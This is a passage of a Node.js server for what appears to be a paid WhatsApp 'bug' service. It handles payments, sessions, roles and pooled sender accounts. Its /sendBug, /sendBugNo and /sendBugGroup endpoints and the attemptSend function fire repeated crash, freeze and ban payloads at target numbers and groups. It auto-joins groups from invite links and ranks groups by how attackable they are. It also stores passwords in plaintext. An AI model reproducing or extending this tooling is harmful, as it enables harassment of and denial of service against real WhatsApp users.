                    expiredDate: expiredStr,
                    parent: 'SYSTEM_PAKASIR',
                    purchasedAt: new Date().toISOString(),
                    purchasedRole: currentOrder.roleName,
                    purchasedPrice: currentOrder.price,
                    uid: crypto.randomBytes(16).toString('hex'),
                    pairId: genPairId(),
                };

                db.push(newUser);
                saveDatabase(db);

                currentOrder.step = 'completed';
                currentOrder.completedAt = new Date().toISOString();
                global.orders.set(orderId, currentOrder);

                return;
            }

            if (checkCount >= maxChecks) {
                clearOrderTimers(currentOrder);
                global.orders.delete(orderId);
                pakasirCancel(orderId, amount);
                clearInterval(pollTimer);
            }

        } catch (err) {
            if (checkCount >= maxChecks) {
                clearOrderTimers(currentOrder);
                global.orders.delete(orderId);
                clearInterval(pollTimer);
            }
        }
    }, PAKASIR_CHECK_INTERVAL * 1000);

    const expireTimer = setTimeout(() => {
        const currentOrder = global.orders.get(orderId);
        if (currentOrder && currentOrder.step === 'waiting_payment') {
            clearOrderTimers(currentOrder);
            global.orders.delete(orderId);
            pakasirCancel(orderId, amount);
        }
    }, PAKASIR_EXPIRE_MINUTES * 60 * 1000);

    orderData.pollTimer = pollTimer;
    orderData.expireTimer = expireTimer;
    global.orders.set(orderId, orderData);

    res.json({ success: true, orderId, qris: payment.payment_number });
});

app.get("/checkOrder", async (req, res) => {
    const { orderId } = req.query;
    if (!orderId) return res.json({ status: 'error', message: 'Order ID required' });

    const order = global.orders.get(orderId);
    if (!order) return res.json({ status: 'not_found' });

    if (order.step === 'completed') return res.json({ status: 'completed', order });

    try {
        const trx = await pakasirCheckStatus(orderId, order.price);
        if (trx && trx.status === 'completed') {
            order.step = 'completed';
            order.completedAt = new Date().toISOString();
            global.orders.set(orderId, order);
            return res.json({ status: 'completed', order });
        }
    } catch (err) {}

    res.json({ status: 'pending' });
});

app.post("/cancelOrder", async (req, res) => {
    const { orderId } = req.body;
    if (!orderId) return res.json({ success: false, message: "Order ID required" });

    const order = global.orders.get(orderId);
    if (order) {
        clearOrderTimers(order);
        await pakasirCancel(orderId, order.price);
        global.orders.delete(orderId);
    }

    res.json({ success: true });
});

app.get("/getOrderStatus", (req, res) => {
    const { orderId } = req.query;
    if (!orderId) return res.json({ valid: false, message: "Order ID required" });

    const order = global.orders.get(orderId);
    if (!order) return res.json({ valid: false, message: "Order not found" });

    res.json({
        valid: true,
        status: order.step,
        order: {
            username: order.username,
            roleName: order.roleName,
            price: order.price,
            createdAt: order.createdAt,
            completedAt: order.completedAt || null,
        }
    });
});

app.get("/debug-orders", (req, res) => {
    const orders = [];
    for (const [key, value] of global.orders) {
        orders.push({
            orderId: key,
            username: value.username,
            role: value.roleName,
            status: value.step,
            createdAt: new Date(value.createdAt).toISOString(),
            completedAt: value.completedAt || null,
        });
    }
    res.json({ total: orders.length, orders });
});

app.get("/debug-pakasir", async (req, res) => {
    const { orderId, amount } = req.query;
    if (!orderId) return res.json({ error: 'orderId required' });

    const amt = parseInt(amount) || 5000;
    try {
        const trx = await pakasirCheckStatus(orderId, amt);
        res.json({ orderId, amount: amt, transaction: trx });
    } catch (err) {
        res.json({ error: err.message });
    }
});

// ─────────────────────────────────────────────────────────────
// 23. ACTIVITY & ONLINE
// ─────────────────────────────────────────────────────────────
app.get("/getMyActivity", (req, res) => {
  const { key } = req.query;
  const keyInfo = activeKeys[key];
  if (!keyInfo) return res.status(401).json({ valid: false, message: "Invalid session key" });

  const username = keyInfo.username;
  const userLogPath = path.join(LOGS_DIR, `${username}.json`);

  try {
    if (!fs.existsSync(userLogPath)) return res.json({ valid: true, activities: [] });

    const logs = JSON.parse(fs.readFileSync(userLogPath, 'utf8'));
    logs.sort((a, b) => b.timestamp - a.timestamp);

    return res.json({ valid: true, activities: logs });
  } catch (err) {
    return res.status(500).json({ valid: false, message: "Gagal mengambil log" });
  }
});

app.post('/api/online/ping', (req, res) => {
  const { username, sessionKey, androidId, role } = req.body;
  if (!username || !sessionKey) return res.status(400).json({ valid: false });

  const db = loadDatabase();
  const user = db.find(u => u.username === username);
  if (!user) return res.json({ valid: false, message: 'User not found' });

  onlineUsers.set(username, {
    lastPing: Date.now(),
    role: role || user.role,
    androidId: androidId || 'unknown'
  });

  try {
    io.to('online_stats').emit('online_count', {
      count: getOnlineUserCount(),
      timestamp: Date.now(),
    });
  } catch (e) {}

  res.json({ valid: true });
});

app.post('/api/online/offline', (req, res) => {
  const { username } = req.body;
  if (!username) return res.status(400).json({ valid: false });
  onlineUsers.delete(username);

  try {
    io.to('online_stats').emit('online_count', {
      count: getOnlineUserCount(),
      timestamp: Date.now(),
    });
  } catch (e) {}

  res.json({ valid: true });
});

app.get('/api/stats', (req, res) => {
  const now = Date.now();
  for (const [username, data] of onlineUsers) {
    if (now - data.lastPing > 30000) onlineUsers.delete(username);
  }

  res.json({
    onlineUsers: onlineUsers.size,
    activeConnections: onlineUsers.size,
  });
});

app.get('/api/online/users', (req, res) => {
  const now = Date.now();
  const users = [];
  for (const [username, data] of onlineUsers) {
    if (now - data.lastPing < 30000) {
      users.push({
        username,
        role: data.role,
        lastPing: new Date(data.lastPing).toISOString(),
      });
    }
  }
  res.json({ valid: true, users });
});

// ─────────────────────────────────────────────────────────────
// 24. PROFILE ENDPOINTS
// ─────────────────────────────────────────────────────────────
app.post('/api/update-profile', upload.single('profile_image'), async (req, res) => {
  try {
    const { username, bio } = req.body;
    const uid = req.headers['x-uid'] || 'default-user';

    if (!username || !bio) {
      return res.status(400).json({ success: false, message: 'Username dan bio harus diisi' });
    }
    if (!req.file) {
      return res.status(400).json({ success: false, message: 'Profile image harus diupload' });
    }

    const usersFile = path.join(__dirname, 'data', 'users.json');
    let users = [];

    if (fs.existsSync(usersFile)) {
      const data = fs.readFileSync(usersFile, 'utf8');
      users = JSON.parse(data);
    }

    let userIndex = users.findIndex(u => u.uid === uid);
    if (userIndex === -1) {
      users.push({
        uid, username, bio,
        profileImage: `/uploads/profiles/${req.file.filename}`,
        createdAt: new Date(), updatedAt: new Date(),
      });
    } else {
      if (users[userIndex].profileImage) {
        const oldImagePath = path.join(__dirname, users[userIndex].profileImage);
        if (fs.existsSync(oldImagePath)) fs.unlinkSync(oldImagePath);
      }

      users[userIndex] = {
        ...users[userIndex], username, bio,
        profileImage: `/uploads/profiles/${req.file.filename}`,
        updatedAt: new Date(),
      };
    }

    fs.writeFileSync(usersFile, JSON.stringify(users, null, 2));

    res.status(200).json({
      success: true, message: 'Profil berhasil diupdate',
      data: { uid, username, bio, profileImage: `/uploads/profiles/${req.file.filename}` },
    });
  } catch (error) {
    res.status(500).json({ success: false, message: 'Gagal mengupdate profil: ' + error.message });
  }
});

app.get('/api/get-profile', (req, res) => {
  try {
    const uid = req.headers['x-uid'] || 'default-user';
    const usersFile = path.join(__dirname, 'data', 'users.json');

    if (!fs.existsSync(usersFile)) {
      return res.status(404).json({ success: false, message: 'User tidak ditemukan' });
    }

    const data = fs.readFileSync(usersFile, 'utf8');
    const users = JSON.parse(data);
    const user = users.find(u => u.uid === uid);

    if (!user) {
      return res.status(404).json({ success: false, message: 'User tidak ditemukan' });
    }

    res.status(200).json({ success: true, data: user });
  } catch (error) {
    res.status(500).json({ success: false, message: 'Gagal mengambil profil' });
  }
});

app.delete('/api/delete-profile-image/:filename', (req, res) => {
  try {
    const filename = req.params.filename;
    const filePath = path.join(uploadDir, filename);

    if (fs.existsSync(filePath)) {
      fs.unlinkSync(filePath);
      res.status(200).json({ success: true, message: 'Gambar profil berhasil dihapus' });
    } else {
      res.status(404).json({ success: false, message: 'Gambar tidak ditemukan' });
    }
  } catch (error) {
    res.status(500).json({ success: false, message: 'Gagal menghapus gambar' });
  }
});

app.use('/uploads', express.static(path.join(__dirname, 'uploads')));

// ─────────────────────────────────────────────────────────────
// 25. VALIDATE / MYINFO / CHANGEPASS
// ─────────────────────────────────────────────────────────────
app.post("/validate", (req, res) => {
  const { username, password, version, androidId } = req.body;

  if (!androidId) return res.json({ valid: false, message: "androidId required" });

  const db = loadDatabase();
  const user = db.find(u => u.username === username && u.password === password);

  if (!user) return res.json({ valid: false, message: "Username atau password salah" });

  if (isExpired(user)) {
    return res.json({ valid: true, expired: true, message: "Akun telah expired." });
  }

  const keyList = loadKeyList();
  const existingSession = keyList.find(e => e.username === username);

  if (existingSession) {
    const oldAndroid = existingSession.androidId;
    const newAndroid = androidId;

    const oldValid = oldAndroid && oldAndroid !== "unknown" && oldAndroid !== "null" && oldAndroid !== "undefined" && oldAndroid !== "";
    const newValid = newAndroid && newAndroid !== "unknown" && newAndroid !== "null" && newAndroid !== "undefined" && newAndroid !== "";

    if (oldValid && newValid && oldAndroid !== newAndroid) {
      console.log(`🚫 LOGIN DITOLAK: ${username} | Lama: ${oldAndroid} | Baru: ${newAndroid}`);
      return res.json({
        valid: false,
        message: "Akun ini sedang login di perangkat lain."
      });
    }
  }

  const key = generateKey();
  activeKeys[key] = {
    username: username,
    created: Date.now(),
    expires: Date.now() + 24 * 60 * 60 * 1000,
  };
  saveActiveKeys();

  recordKey({
    username, key,
    role: user.role || 'member',
    ip: req.headers['x-forwarded-for']?.split(',')[0]?.trim() || req.ip || 'unknown',
    androidId: androidId,
  });

  saveUserLog(username, "login", "Login Berhasil",
    `IP: ${req.headers['x-forwarded-for']?.split(',')[0]?.trim() || req.ip} | Device: ${androidId}`);

  return res.json({
    valid: true,
    expired: false,
    key: key,
    expiredDate: user.expiredDate,
    role: user.role || "member",
    listBug: bugs,
    news: news,
    username: user.username,
  });
});

app.get("/myInfo", (req, res) => {
  const { username, password, androidId, key } = req.query;

  const db = loadDatabase();
  const user = db.find(u => u.username === username && u.password === password);
  const keyList = loadKeyList();
  const userKey = keyList.find(k => k.username === username);

  if (!userKey) return res.json({ valid: false, reason: "session" });
  if (userKey.androidId !== androidId) return res.json({ valid: false, reason: "device" });
  if (!user) return res.json({ valid: false });
  if (isExpired(user)) return res.json({ valid: true, expired: true });

  recordKey({
    username, key,
    role: user.role || 'member',
    ip: req.headers['x-forwarded-for']?.split(',')[0]?.trim() || req.ip,
    androidId
  });

  if (key && activeKeys[key]) {
    activeKeys[key].expires = Date.now() + 24 * 60 * 60 * 1000;
  }

  return res.json({
    valid: true,
    expired: false,
    key,
    username: user.username,
    password: "******",
    expiredDate: user.expiredDate,
    role: user.role || "member",
    listBug: bugs,
    news: news
  });
});

app.post("/changepass", (req, res) => {
  const { username, oldPass, newPass } = req.body;
  if (!username || !oldPass || !newPass) {
    return res.json({ success: false, message: "Incomplete data" });
  }

  const db = loadDatabase();
  const idx = db.findIndex(u => u.username === username && u.password === oldPass);
  if (idx === -1) return res.json({ success: false, message: "Invalid credentials" });

  db[idx].password = newPass;
  saveDatabase(db);

  return res.json({ success: true, message: "Password updated successfully" });
});

// ─────────────────────────────────────────────────────────────
// 26. QUEUE SYSTEM
// ─────────────────────────────────────────────────────────────
const requestQueue = [];
let isProcessing = false;

async function processQueue() {
  if (isProcessing || requestQueue.length === 0) return;
  isProcessing = true;

  while (requestQueue.length > 0) {
    const { task, resolve, reject } = requestQueue.shift();
    try {
      const result = await task();
      resolve(result);
    } catch (err) {
      reject(err);
    }
    await sleep(500);
  }

  isProcessing = false;
}

function addToQueue(task) {
  return new Promise((resolve, reject) => {
    requestQueue.push({ task, resolve, reject });
    processQueue();
  });
}

app.get("/queueStatus", (req, res) => {
  res.json({
    queued: requestQueue.length,
    processing: isProcessing
  });
});

// ─────────────────────────────────────────────────────────────
// 27. BUG ENDPOINTS
// ─────────────────────────────────────────────────────────────
app.get("/sendBug", async (req, res) => {
  try {
    const { key, bug } = req.query;
    let { target } = req.query;
    const senderMode = req.query.senderMode || 'private';

    const keyInfo = activeKeys[key];
    if (!keyInfo) return res.json({ valid: false });

    const db = loadDatabase();
    const user = db.find(u => u.username === keyInfo.username);
    if (!user) return res.json({ valid: false });

    const roleCooldowns = {
      developer: 5, teamproject: 5, ceo: 5, highowner: 5,
      owner: 5, admin: 5, partner: 5, moderator: 5,
      vip: 5, reseller: 50, member: 100,
    };
    const role = user.role || "member";
    const cooldownSeconds = roleCooldowns[role] || 60;

    if (!user.lastSend) user.lastSend = 0;
    const now = Date.now();
    const diffSeconds = Math.floor((now - user.lastSend) / 1000);

    if (diffSeconds < cooldownSeconds) {
      return res.json({
        valid: true, sended: false, cooldown: true,
        wait: cooldownSeconds - diffSeconds,
      });
    }

    let sock = await checkActiveSessionInFolder(user.username);
    if (!sock) {
      return res.json({ valid: true, sended: false, cooldown: false, error: 'NO_PRIVATE_SOCKET' });
    }

    user.lastSend = now;
    try { saveDatabase(db); } catch (e) {}

    res.json({ valid: true, sended: true, cooldown: false, role, senderMode, sockSource: 'PRIVATE' });

    setImmediate(async () => {
      try {
        await attemptSend(sock, target, bug, user);
      } catch (bgErr) {}
    });

  } catch (mainErr) {
    if (!res.headersSent) {
      res.status(500).json({ valid: false, error: 'INTERNAL_ERROR', message: mainErr.message });
    }
  }
});

app.get("/sendBugNo", async (req, res) => {
  try {
    const { key, bug } = req.query;
    let { target } = req.query;
    const senderMode = req.query.senderMode || 'private';

    const keyInfo = activeKeys[key];
    if (!keyInfo) return res.json({ valid: false, message: "Invalid key." });

    const db = loadDatabase();
    const user = db.find(u => u.username === keyInfo.username);
    if (!user) return res.json({ valid: false, message: "User tidak ditemukan." });

    const validBug = BugNomor.find(b => b.bug_id === bug);
    if (!validBug) {
      return res.json({
        valid: false, error: 'INVALID_BUG',
        message: `Bug '${bug}' bukan bug nomor.`
      });
    }

    const roleCooldowns = {
      developer: 5, teamproject: 5, ceo: 5, highowner: 5,
      owner: 5, admin: 5, partner: 5, moderator: 5,
      vip: 5, reseller: 50, member: 100,
    };
    const role = user.role || "member";
    const cooldownSeconds = roleCooldowns[role] || 60;

    if (!user.lastSend) user.lastSend = 0;
    const now = Date.now();
    const diffSeconds = Math.floor((now - user.lastSend) / 1000);

    if (diffSeconds < cooldownSeconds) {
      return res.json({
        valid: true, sended: false, cooldown: true,
        wait: cooldownSeconds - diffSeconds,
      });
    }

    let sock = null;
    let sockSource = '';

    if (senderMode === 'global') {
      let availableSocks = [];
      const baseDir = path.join(__dirname, 'permenmd');
      if (fs.existsSync(baseDir)) {
        const allUsers = fs.readdirSync(baseDir).filter(p => fs.lstatSync(path.join(baseDir, p)).isDirectory());
        for (const u of allUsers) {
          const uPath = path.join(baseDir, u);
          const files = fs.readdirSync(uPath).filter(f => f.endsWith(".json"));
          files.forEach(f => {
            const sessionName = path.basename(f, ".json");
            if (activeConnections[sessionName]) availableSocks.push(activeConnections[sessionName]);
          });
        }
      }
      if (availableSocks.length === 0) {
        return res.json({ valid: true, sended: false, cooldown: false, error: 'NO_GLOBAL_SOCKET' });
      }
      sock = availableSocks[Math.floor(Math.random() * availableSocks.length)];
      sockSource = `GLOBAL (${availableSocks.length})`;
    } else if (user.role === 'vip') {
      let availableSocks = [];
      const vipPath = path.join(__dirname, 'vip');
      if (fs.existsSync(vipPath)) availableSocks.push(...getActiveSocketsFromPath(vipPath));
      const userPath = path.join('permenmd', user.username);
      if (fs.existsSync(userPath)) availableSocks.push(...getActiveSocketsFromPath(userPath));

      if (availableSocks.length === 0) {
        return res.json({ valid: true, sended: false, cooldown: false, error: 'NO_VIP_SOCKET' });
      }
      sock = availableSocks[Math.floor(Math.random() * availableSocks.length)];
      sockSource = `VIP (${availableSocks.length})`;
    } else {
      sock = await checkActiveSessionInFolder(user.username);
      if (!sock) {
        return res.json({ valid: true, sended: false, cooldown: false, error: 'NO_PRIVATE_SOCKET' });
      }
      sockSource = `PRIVATE (${user.username})`;
    }

    user.lastSend = now;
    try { saveDatabase(db); } catch (e) {}

    res.json({
      valid: true, sended: true, cooldown: false,
      role, senderMode, sockSource, type: 'nomor',
    });

    setImmediate(async () => {
      try {
        saveUserLog(user.username, "bug", `Kirim Bug Nomor: ${bug.toUpperCase()}`,
          `Target: ${target} | Mode: ${senderMode} | Source: ${sockSource}`);
        await attemptSend(sock, target, bug, user);
      } catch (bgErr) {}
    });

  } catch (err) {
    if (!res.headersSent) {
      res.status(500).json({ valid: false, error: 'INTERNAL_ERROR', message: err.message });
    }
  }
});

app.get("/sendBugGroup", async (req, res) => {
  try {
    const { key, bug } = req.query;
    let { target } = req.query;
    const senderMode = req.query.senderMode || 'private';

    const keyInfo = activeKeys[key];
    if (!keyInfo) return res.json({ valid: false, message: "Invalid key." });

    const db = loadDatabase();
    const user = db.find(u => u.username === keyInfo.username);
    if (!user) return res.json({ valid: false, message: "User tidak ditemukan." });

    const validBug = BugGroup.find(b => b.bug_id === bug);
    if (!validBug) {
      return res.json({
        valid: false, error: 'INVALID_BUG',
        message: `Bug '${bug}' bukan bug group.`
      });
    }

    const isGroupJid = target.endsWith("@g.us");
    const isGroupLink = /chat\.whatsapp\.com\/[A-Za-z0-9]+/.test(target);

    if (!isGroupJid && !isGroupLink) {
      return res.json({
        valid: false, error: 'INVALID_TARGET',
        message: 'Target harus JID grup atau link grup.'
      });
    }

    const roleCooldowns = {
      developer: 5, teamproject: 5, ceo: 5, highowner: 5,
      owner: 5, admin: 5, partner: 5, moderator: 5,
      vip: 5, reseller: 50, member: 100,
    };
    const role = user.role || "member";
    const cooldownSeconds = roleCooldowns[role] || 60;

    if (!user.lastSend) user.lastSend = 0;
    const now = Date.now();
    const diffSeconds = Math.floor((now - user.lastSend) / 1000);

    if (diffSeconds < cooldownSeconds) {
      return res.json({
        valid: true, sended: false, cooldown: true,
        wait: cooldownSeconds - diffSeconds,
      });
    }

    let sock = null;
    let sockSource = '';

    if (senderMode === 'global') {
      let availableSocks = [];
      const baseDir = path.join(__dirname, 'permenmd');
      if (fs.existsSync(baseDir)) {
        const allUsers = fs.readdirSync(baseDir).filter(p => fs.lstatSync(path.join(baseDir, p)).isDirectory());
        for (const u of allUsers) {
          const uPath = path.join(baseDir, u);
          const files = fs.readdirSync(uPath).filter(f => f.endsWith(".json"));
          files.forEach(f => {
            const sessionName = path.basename(f, ".json");
            if (activeConnections[sessionName]) availableSocks.push(activeConnections[sessionName]);
          });
        }
      }
      if (availableSocks.length === 0) {
        return res.json({ valid: true, sended: false, cooldown: false, error: 'NO_GLOBAL_SOCKET' });
      }
      sock = availableSocks[Math.floor(Math.random() * availableSocks.length)];
      sockSource = `GLOBAL (${availableSocks.length})`;
    } else if (user.role === 'vip') {
      let availableSocks = [];
      const vipPath = path.join(__dirname, 'vip');
      if (fs.existsSync(vipPath)) availableSocks.push(...getActiveSocketsFromPath(vipPath));
      const userPath = path.join('permenmd', user.username);
      if (fs.existsSync(userPath)) availableSocks.push(...getActiveSocketsFromPath(userPath));

      if (availableSocks.length === 0) {
        return res.json({ valid: true, sended: false, cooldown: false, error: 'NO_VIP_SOCKET' });
      }
      sock = availableSocks[Math.floor(Math.random() * availableSocks.length)];
      sockSource = `VIP (${availableSocks.length})`;
    } else {
      sock = await checkActiveSessionInFolder(user.username);
      if (!sock) {
        return res.json({ valid: true, sended: false, cooldown: false, error: 'NO_PRIVATE_SOCKET' });
      }
      sockSource = `PRIVATE (${user.username})`;
    }

    user.lastSend = now;
    try { saveDatabase(db); } catch (e) {}

    res.json({
      valid: true, sended: true, cooldown: false,
      role, senderMode, sockSource, type: 'group',
      targetType: isGroupLink ? 'link' : 'jid',
    });

    setImmediate(async () => {
      try {
        saveUserLog(user.username, "bug", `Kirim Bug Group: ${bug.toUpperCase()}`,
          `Target: ${target} | Mode: ${senderMode} | Type: ${isGroupLink ? 'link' : 'jid'}`);
        await attemptSend(sock, target, bug, user);
      } catch (bgErr) {}
    });

  } catch (err) {
    if (!res.headersSent) {
      res.status(500).json({ valid: false, error: 'INTERNAL_ERROR', message: err.message });
    }
  }
});

app.get("/getBugLists", (req, res) => {
  const { key } = req.query;
  const keyInfo = activeKeys[key];
  if (!keyInfo) {
    return res.status(401).json({ valid: false, error: "Invalid session key" });
  }

  res.json({
    valid: true,
    nomor: BugNomor,
    group: BugGroup,
    timestamp: Date.now(),
  });
});

// ─────────────────────────────────────────────────────────────
// 28. MY GROUPS
// ─────────────────────────────────────────────────────────────
app.get("/myGroups", async (req, res) => {
  const { key, senderMode = 'private' } = req.query;
  const keyInfo = activeKeys[key];
  if (!keyInfo) return res.status(401).json({ valid: false, error: "Invalid session key" });

  const db = loadDatabase();
  const user = db.find(u => u.username === keyInfo.username);
  if (!user) return res.status(401).json({ valid: false, error: "User not found" });

  try {
    let socks = [];

    if (senderMode === 'global') {
      const baseDir = path.join(__dirname, 'permenmd');
      if (fs.existsSync(baseDir)) {
        for (const u of fs.readdirSync(baseDir)) {
          const uPath = path.join(baseDir, u);
          if (!fs.lstatSync(uPath).isDirectory()) continue;
          socks.push(...getActiveSocketsFromPath(uPath));
        }
      }
    } else if (user.role === 'vip') {
      const vipPath = path.join(__dirname, 'vip');
      if (fs.existsSync(vipPath)) socks.push(...getActiveSocketsFromPath(vipPath));
      const userPath = path.join('permenmd', user.username);
      if (fs.existsSync(userPath)) socks.push(...getActiveSocketsFromPath(userPath));
    } else {
      const userPath = path.join('permenmd', user.username);
      if (fs.existsSync(userPath)) socks.push(...getActiveSocketsFromPath(userPath));
    }

    if (socks.length === 0) {
      return res.json({
        valid: true,
        groups: [],
        noSender: true,
        message: "TAMBAH SENDER DAHULU"
      });
    }

    const seen = new Set();
    const allGroups = [];

    for (const sock of socks.slice(0, 3)) {
      try {
        const groups = await sock.groupFetchAllParticipating();
        for (const [jid, meta] of Object.entries(groups)) {
          if (seen.has(jid)) continue;
          seen.add(jid);

          const isLocked = meta.announce === true;

          allGroups.push({
            id: jid,
            name: meta.subject || 'Unknown Group',
            memberCount: meta.participants?.length || 0,
            isLocked: isLocked,
            status: isLocked ? 'Terkunci' : 'Terbuka',
            canBug: !isLocked,
          });
        }
      } catch (e) {}
    }

    allGroups.sort((a, b) => {
      if (a.canBug === b.canBug) return b.memberCount - a.memberCount;
      return a.canBug ? -1 : 1;
    });

    res.json({
      valid: true,
      groups: allGroups,
      noSender: false,
      senderCount: socks.length,
      totalGroups: allGroups.length,
      buggable: allGroups.filter(g => g.canBug).length,
    });
  } catch (err) {
    res.status(500).json({ valid: false, error: err.message });
  }
});

// ─────────────────────────────────────────────────────────────
// 29. ATTEMPT SEND (BUG LOGIC)
// ─────────────────────────────────────────────────────────────
async function attemptSend(sock, target, bug, user) {
  try {
    let targetJid = "";
    const groupRegex = /chat\.whatsapp\.com\/([A-Za-z0-9]+)/;

    if (groupRegex.test(target)) {
      const inviteCode = target.match(groupRegex)[1];
      let groupInfo;
      try {
        groupInfo = await sock.groupGetInviteInfo(inviteCode);
      } catch (e) {
        throw new Error("Invite group invalid / expired");
      }

      targetJid = groupInfo.id;

      try {
        await sock.groupAcceptInvite(inviteCode);
      } catch (e) {}

    } else if (target.endsWith("@g.us")) {
      targetJid = target;
    } else {
      const cleanNumber = target.replace(/\D/g, "");
      targetJid = cleanNumber + "@s.whatsapp.net";
    }

    switch (bug) {

      case "hardnewss":
        for (let i = 0; i < 50; i++) {
          await DelayVisib(sock, targetJid);
          await delayhardexos(sock, targetJid);
          await delayhardexoss(sock, targetJid);
          await freezeexoo(sock, targetJid);
          await sleep(1700);
        }
        break;
        
        case "buglowandro":
        for (let i = 0; i < 70; i++) {
          await delayhardexos(sock, targetJid);
          await delayhardexoss(sock, targetJid);
          await sleep(1700);
        }
        break;
        
        case "freezenewnih":
        for (let i = 0; i < 10; i++) {
          await FrezeHardss(sock, targetJid);
          await sleep(1700);
        }
        break;
        
        case "buldozerhard":
        for (let i = 0; i < 70; i++) {
          await BulldozerV1(sock, targetJid);
          await BulldozerV2(sock, targetJid);
          await BulldozerV3(sock, targetJid);
          await sleep(1700);
        }
        break;
        
        case "kekalahantelak":
        for (let i = 0; i < 70; i++) {
          await DelayVisib(sock, targetJid);
          await delayhardexos(sock, targetJid);
          await delayhardexoss(sock, targetJid);
          await freezeexoo(sock, targetJid);
          await sleep(1700);
        }
        break;
        
        case "delaynih":
        for (let i = 0; i < 70; i++) {
          await DelayVisib(sock, targetJid);
          await delayhardexos(sock, targetJid);
          await delayhardexoss(sock, targetJid);
          await freezeexoo(sock, targetJid);
          await sleep(1700);
        }
        break;

      case "ban_nido":
        for (let i = 0; i < 25; i++) {
          try {
            await bangroupnew(sock, targetJid);
            console.log(`✅ ban_nido ${i+1}/5 OK`);
          } catch (e) {
            console.log(`❌ ban_nido ${i+1}/5 gagal: ${e.message}`);
          }
          await sleep(2000);
        }
        break;

      case "fc_groups":
        for (let i = 0; i < 100; i++) {
          try {
            await DelayVisib(sock, targetJid);
            console.log(`✅ FC GROUP ${i+1}/100 OK`);
          } catch (e) {
            console.log(`❌ Fc Group ${i+1}/100 gagal: ${e.message}`);
          }
          await sleep(1700);
        }
        break;

      default:
        throw new Error(`Unknown bug type: ${bug}`);
    }

    return true;
  } catch (err) {
    return false;
  }
}

// ─────────────────────────────────────────────────────────────
// 30. SENDER HELPERS
// ─────────────────────────────────────────────────────────────
function getActiveCredsInFolder(subfolderName) {
  const folderPath = path.join('permenmd', subfolderName);
  if (!fs.existsSync(folderPath)) return [];

  const jsonFiles = fs.readdirSync(folderPath).filter(f => f.endsWith(".json"));
  const activeCreds = [];

  for (const file of jsonFiles) {
    const sessionName = `${path.basename(file, ".json")}`;
    if (activeConnections[sessionName]) {
      activeCreds.push({ sessionName });
    }
  }

  return activeCreds;
}

app.get("/getSenderStats", (req, res) => {
  const { key } = req.query;
  const keyInfo = activeKeys[key];
  if (!keyInfo) return res.status(401).json({ error: "Invalid session key" });

  const username = keyInfo.username;
  const baseDir = 'permenmd';
  let privateCount = 0;
  let globalCount = 0;

  try {
    const userPath = path.join(__dirname, baseDir, username);
    if (fs.existsSync(userPath)) {
      const files = fs.readdirSync(userPath).filter(f => f.endsWith(".json"));
      files.forEach(f => {
        const sessionName = path.basename(f, ".json");
        if (activeConnections[sessionName]) privateCount++;
      });
    }

    if (fs.existsSync(baseDir)) {
      const allUsers = fs.readdirSync(baseDir).filter(p => {
        const pPath = path.join(baseDir, p);
        return fs.lstatSync(pPath).isDirectory();
      });

      allUsers.forEach(u => {
        const uPath = path.join(baseDir, u);
        if (fs.existsSync(uPath)) {
          const files = fs.readdirSync(uPath).filter(f => f.endsWith(".json"));
          files.forEach(f => {
            const sessionName = path.basename(f, ".json");
            if (activeConnections[sessionName]) globalCount++;
          });
        }
      });
    }

    res.json({ valid: true, private: privateCount, global: globalCount });
  } catch (err) {
    res.status(500).json({ valid: false, error: "Server Error" });
  }
});

app.get("/mySender", (req, res) => {
  const { key } = req.query;
  const keyInfo = activeKeys[key];
  if (!keyInfo) return res.status(401).json({ error: "Invalid session key" });

  const db = loadDatabase();
  const user = db.find(u => u.username === keyInfo.username);
  if (!user) return res.status(401).json({ error: "User not found" });

  let conns = [];

  if (user.role === 'vip') {
    const vipPath = path.join(__dirname, 'vip');
    if (fs.existsSync(vipPath)) {
      const vipFiles = fs.readdirSync(vipPath).filter(f => f.endsWith(".json"));
      vipFiles.forEach(f => {
        const name = path.basename(f, '.json');
        if (activeConnections[name]) conns.push({ sessionName: name, source: 'vip' });
      });
    }

    const userPath = path.join('permenmd', user.username);
    if (fs.existsSync(userPath)) {
      const userFiles = fs.readdirSync(userPath).filter(f => f.endsWith(".json"));
      userFiles.forEach(f => {
        const name = path.basename(f, '.json');
        if (activeConnections[name]) conns.push({ sessionName: name, source: 'personal' });
      });
    }
  } else {
    conns = getActiveCredsInFolder(user.username);
  }

  return res.json({ valid: true, connections: conns });
});

app.get("/getPairing", async (req, res) => {
  const { key, number } = req.query;
  const keyInfo = activeKeys[key];
  if (!keyInfo) return res.json({ valid: false });

  const db = loadDatabase();
  const user = db.find(u => u.username === keyInfo.username);
  if (!user) return res.status(401).json({ error: "Invalid session key" });
  if (!number) return res.status(400).json({ error: "Number is required" });

  try {
    const baseDir = path.join("permenmd", user.username);
    const sessionDir = path.join(baseDir, number);

    if (fs.existsSync(sessionDir)) {
      fs.rmSync(sessionDir, { recursive: true, force: true });
    }

    if (!fs.existsSync(baseDir)) fs.mkdirSync(baseDir, { recursive: true });
    fs.mkdirSync(sessionDir, { recursive: true });

    const { state, saveCreds } = await useMultiFileAuthState(sessionDir);
    const { version } = await fetchLatestBaileysVersion();

    const sock = makeWASocket({
      keepAliveIntervalMs: 50000,
      logger: pino({ level: "silent" }),
      auth: state,
      syncFullHistory: true,
      markOnlineOnConnect: true,
      connectTimeoutMs: 60000,
      defaultQueryTimeoutMs: 0,
      generateHighQualityLinkPreview: true,
      browser: ["Ubuntu", "Chrome", "20.0.04"],
      version
    });

    sock.ev.on("creds.update", saveCreds);

    sock.ev.on("connection.update", async ({ connection, lastDisconnect }) => {
      if (connection === "close") {
        const isLoggedOut = lastDisconnect?.error?.output?.statusCode === DisconnectReason.loggedOut;
        if (!isLoggedOut) {
          await waiting(3000);
          await pairingWa(number, user.username);
        } else {
          delete activeConnections[number];
        }
      }
    });

    if (!sock.authState.creds.registered) {
      await waiting(1200);
      const code = await sock.requestPairingCode(number, "XXXXXXXX");
      if (code) return res.json({ valid: true, number, pairingCode: code });
      return res.json({ valid: false });
    }

    return res.json({ valid: false });
  } catch (err) {
    return res.status(500).json({ error: err.message });
  }
});

// ─────────────────────────────────────────────────────────────
// 31. USER MANAGEMENT ENDPOINTS
// ─────────────────────────────────────────────────────────────
app.get("/createAccount", async (req, res) => {
  const { key, newUser, pass, day } = req.query;
  const keyInfo = activeKeys[key];
  if (!keyInfo) return res.json({ valid: false, error: true, message: "Invalid key." });

  const db = loadDatabase();
  const creator = db.find(u => u.username === keyInfo.username);

  if (!creator || creator.role !== "owner") {
    return res.json({ valid: true, authorized: false, message: "Hanya Owner." });
  }

  const roleLimits = { owner: 100, admin: 80, reseller: 30 };
  const currentLimit = roleLimits[creator.role];
